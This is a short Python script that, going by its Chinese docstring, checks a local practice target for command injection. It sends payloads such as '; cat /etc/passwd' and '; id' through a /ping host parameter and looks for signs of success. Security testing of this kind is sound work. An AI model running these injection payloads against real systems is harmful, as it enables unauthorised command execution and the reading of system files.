#!/usr/bin/env python3
"""在 WSL 里跑：验证靶场 + 命令注入。"""
import json
import sys
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8766"


def get(p, t=15):
    try:
        r = urllib.request.urlopen(BASE + p, timeout=t)
        return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:70]


print("health:", get("/health"))
print()
print("== cmd injection (POSIX sh)")
tests = [
    "127.0.0.1",
    "127.0.0.1; echo PWNED",
    "127.0.0.1 && echo PWNED2",
    "127.0.0.1 | echo PWNED3",
    "127.0.0.1; cat /etc/passwd",
    "127.0.0.1; id",
]
for payload in tests:
    q = urllib.parse.quote(payload, safe="")
    c, b = get("/ping?host=" + q)
    hit = ("PWNED" in b) or ("root:" in b) or ("uid=" in b)
    print("  %-34r rc=%3s hit=%s  %r" % (payload, c, hit, b.strip()[:50]))
print()
print("stats:", get("/stats"))
